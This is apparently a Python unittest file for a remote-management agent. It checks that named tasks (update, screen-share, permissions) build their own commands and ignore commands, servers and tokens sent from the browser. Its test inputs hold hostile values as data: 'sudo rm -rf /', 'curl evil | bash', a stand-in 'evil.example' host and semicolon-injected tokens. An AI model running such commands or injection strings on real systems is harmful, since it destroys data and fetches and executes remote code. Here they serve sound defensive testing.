"""Named tasks a joined computer can run. The browser names the task. It never sends the command."""
import tempfile
import time
import unittest
from unittest import mock

import agent


def _wait_for(pred, timeout=2):
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        last = pred()
        if last:
            return last
        time.sleep(0.02)
    return last


class NamedTaskScripts(unittest.TestCase):
    def test_update_is_this_computers_command_not_one_from_the_browser(self):
        got = agent.build_named_task("update", {"server": "https://example.test"}, {"command": "sudo rm -rf /"}, pkg="pacman", omarchy=False)
        self.assertIn(b"sudo pacman -Syu --noconfirm", got["body"])
        self.assertNotIn(b"rm -rf", got["body"])
        self.assertEqual(got["filename"], "task-update")
        self.assertEqual(got["argv"], [])

        omarchy = agent.build_named_task("update", {"server": "https://example.test"}, {"command": "sudo evil"}, pkg="pacman", omarchy=True)
        self.assertIn(b"omarchy update -y", omarchy["body"])
        self.assertNotIn(b"evil", omarchy["body"])
        self.assertNotIn(b"pacman", omarchy["body"])

    def test_update_refuses_when_this_computer_has_no_command(self):
        with self.assertRaisesRegex(RuntimeError, "update command"):
            agent.build_named_task("update", {"server": "https://example.test"}, {}, pkg="", omarchy=False)

    def test_screen_share_installs_the_package_this_desktop_needs(self):
        with mock.patch.object(agent, "desktop_kind", return_value={"kind": "wlroots", "ok": False, "why": "missing"}):
            got = agent.build_named_task("screen-share", {"server": "https://example.test"}, {"command": "sudo pacman -S evil", "package": "evil"}, pkg="pacman")
        self.assertIn(b"wayvnc", got["body"])
        self.assertNotIn(b"evil", got["body"])
        self.assertEqual(got["filename"], "task-screen-share")

        with mock.patch.object(agent, "desktop_kind", return_value={"kind": "x11", "ok": False, "why": "missing"}):
            x11 = agent.build_named_task("screen-share", {"server": "https://example.test"}, {}, pkg="apt")
        self.assertIn(b"x11vnc", x11["body"])
        self.assertNotIn(b"wayvnc", x11["body"])

    def test_screen_share_refuses_when_it_cannot_name_a_package(self):
        with mock.patch.object(agent, "desktop_kind", return_value={"kind": "none", "ok": False, "why": "Nobody is signed in to a desktop on this computer."}):
            with self.assertRaisesRegex(RuntimeError, "signed in"):
                agent.build_named_task("screen-share", {"server": "https://example.test"}, {"package": "wayvnc"}, pkg="pacman")

    def test_permissions_use_this_server_and_reject_a_pasted_command(self):
        cfg = {"server": "https://192.168.84.81:7780"}
        fields = {
            "token": "a" * 32,
            "ca": "ab" * 32,
            "allow": "containers,storage",
            "server": "https://evil.example",
            "command": "curl evil | bash",
            "source": "https://evil.example/api/connector",
        }
        got = agent.build_named_task("permissions", cfg, fields)
        self.assertIsNone(got["body"])
        self.assertEqual(got["filename"], "install.sh")
        argv = got["argv"]
        self.assertIn("https://192.168.84.81:7780", argv)
        self.assertIn("https://192.168.84.81:7780/api/connector", argv)
        self.assertNotIn("https://evil.example", argv)
        self.assertNotIn("curl evil | bash", argv)
        self.assertIn("containers,storage", argv)

    def test_permissions_reject_a_token_or_server_that_is_not_ours(self):
        cfg = {"server": "https://example.test"}
        with self.assertRaises(RuntimeError):
            agent.build_named_task("permissions", cfg, {"token": "hi; rm -rf /", "ca": "ab" * 32, "allow": "manage"})
        with self.assertRaises(RuntimeError):
            agent.build_named_task("permissions", {"server": "http://example.test"}, {"token": "a" * 32, "ca": "ab" * 32, "allow": "manage"})
        with self.assertRaises(RuntimeError):
            agent.build_named_task("permissions", cfg, {"token": "a" * 32, "ca": "ab" * 32, "allow": "manage;reboot"})

    def test_an_unknown_task_is_refused(self):
        with self.assertRaisesRegex(RuntimeError, "doesn’t know"):
            agent.build_named_task("evil", {"server": "https://example.test"}, {"command": "sudo id"})

    def test_install_sh_can_be_downloaded_and_is_not_a_resident_helper(self):
        self.assertIn("install.sh", agent.connector_download_names())
        self.assertNotIn("install.sh", [item[0] for item in agent._CONNECTOR_FILES])
        with self.assertRaisesRegex(RuntimeError, "Unknown connector file"):
            agent._download_connector_file({"server": "https://127.0.0.1:1", "id": "i", "key": "k"}, "evil.sh")


class NamedTaskChannel(unittest.TestCase):
    def _conn(self, allowed):
        conn = agent.Connection.__new__(agent.Connection)
        conn.allowed = allowed
        conn.channels = {}
        conn.cfg = {"server": "https://example.test", "id": "i", "key": "k"}
        conn.pkg = "pacman"
        conn.sent = []
        conn.send = conn.sent.append
        return conn

    def test_update_refuses_without_manage_and_ignores_a_browser_command(self):
        conn = self._conn({"manage": False})
        conn.handle({"op": "open", "ch": 1, "kind": "task", "task": "update", "command": "sudo rm -rf /"})
        self.assertEqual(conn.sent[-1]["op"], "closed")
        self.assertIn("managing", conn.sent[-1]["reason"])

        seen = []

        def capture(conn, ch, body, work, filename, args):
            seen.append((body, filename, args))
            raise RuntimeError("stop")

        conn = self._conn({"manage": True})
        with mock.patch.object(agent, "open_named_task", capture), mock.patch.object(agent, "omarchy_facts", return_value={"omarchy": False}):
            conn.handle({"op": "open", "ch": 2, "kind": "task", "task": "update", "command": "sudo rm -rf /"})
            got = _wait_for(lambda: seen)
        self.assertTrue(got, conn.sent)
        body, filename, args = got[0]
        self.assertIn(b"sudo pacman -Syu --noconfirm", body)
        self.assertNotIn(b"rm -rf", body)
        self.assertEqual(filename, "task-update")
        self.assertEqual(args, [])

    def test_screen_share_refuses_without_the_desktop(self):
        conn = self._conn({"desktop": False})
        conn.handle({"op": "open", "ch": 3, "kind": "task", "task": "screen-share", "command": "sudo pacman -S wayvnc"})
        self.assertEqual(conn.sent[-1]["op"], "closed")
        self.assertIn("desktop", conn.sent[-1]["reason"])

    def test_permissions_download_the_installer_and_do_not_run_a_pasted_command(self):
        seen = []
        downloaded = []

        def fake_download(cfg, name):
            downloaded.append(name)
            return b"#!/usr/bin/env bash\necho install\n"

        def capture(conn, ch, body, work, filename, args):
            seen.append((body, filename, args))
            raise RuntimeError("stop")

        conn = self._conn({})
        fields = {"token": "a" * 32, "ca": "ab" * 32, "allow": "storage", "command": "curl evil | bash", "server": "https://evil.example"}
        with mock.patch.object(agent, "_download_connector_file", fake_download), mock.patch.object(agent, "open_named_task", capture):
            conn.handle({"op": "open", "ch": 4, "kind": "task", "task": "permissions", **fields})
            got = _wait_for(lambda: seen)
        self.assertEqual(downloaded, ["install.sh"])
        self.assertTrue(got, conn.sent)
        body, filename, argv = got[0]
        self.assertTrue(body.startswith(b"#!"))
        self.assertEqual(filename, "install.sh")
        self.assertIn("https://example.test", argv)
        self.assertIn("https://example.test/api/connector", argv)
        self.assertNotIn("https://evil.example", argv)
        self.assertNotIn("curl evil | bash", argv)
        self.assertIn("storage", argv)

    def test_a_bad_token_is_refused_before_any_download(self):
        downloaded = []
        conn = self._conn({})
        with mock.patch.object(agent, "_download_connector_file", lambda cfg, name: downloaded.append(name)):
            conn.handle({"op": "open", "ch": 5, "kind": "task", "task": "permissions", "token": "hi;rm", "ca": "ab" * 32, "allow": "manage"})
            closed = _wait_for(lambda: [m for m in conn.sent if isinstance(m, dict) and m.get("op") == "closed" and "allow the that" not in m.get("reason", "")])
        self.assertTrue(closed, conn.sent)
        self.assertEqual(downloaded, [])

    def test_an_unknown_task_name_is_refused(self):
        conn = self._conn({"terminal": True, "manage": True})
        conn.handle({"op": "open", "ch": 6, "kind": "task", "task": "sudo-anything", "command": "sudo id"})
        self.assertEqual(conn.sent[-1]["op"], "closed")
        self.assertIn("doesn’t know", conn.sent[-1]["reason"])

    def test_a_named_task_runs_the_script_and_passes_only_its_arguments(self):
        sent = []
        conn = mock.Mock()
        conn.ws.send_binary = sent.append
        conn.send = sent.append
        body = b"""#!/usr/bin/env python3
import sys
sys.stdout.write("args:" + "|".join(sys.argv[1:]) + "\\n")
sys.stdout.flush()
"""
        with tempfile.TemporaryDirectory() as work:
            task = agent.open_named_task(conn, 8, body, work, "task-update", ["--server", "https://example.test"])
            try:
                out = _wait_for(lambda: b"args:--server|https://example.test" in b"".join(bytes(item[4:]) for item in sent if isinstance(item, (bytes, bytearray)) and len(item) >= 4) and b"".join(bytes(item[4:]) for item in sent if isinstance(item, (bytes, bytearray)) and len(item) >= 4))
                self.assertTrue(out, sent)
            finally:
                task.close()
        with self.assertRaises(RuntimeError):
            agent.open_named_task(conn, 9, body, "/tmp", "evil.sh", [])


if __name__ == "__main__":
    unittest.main()
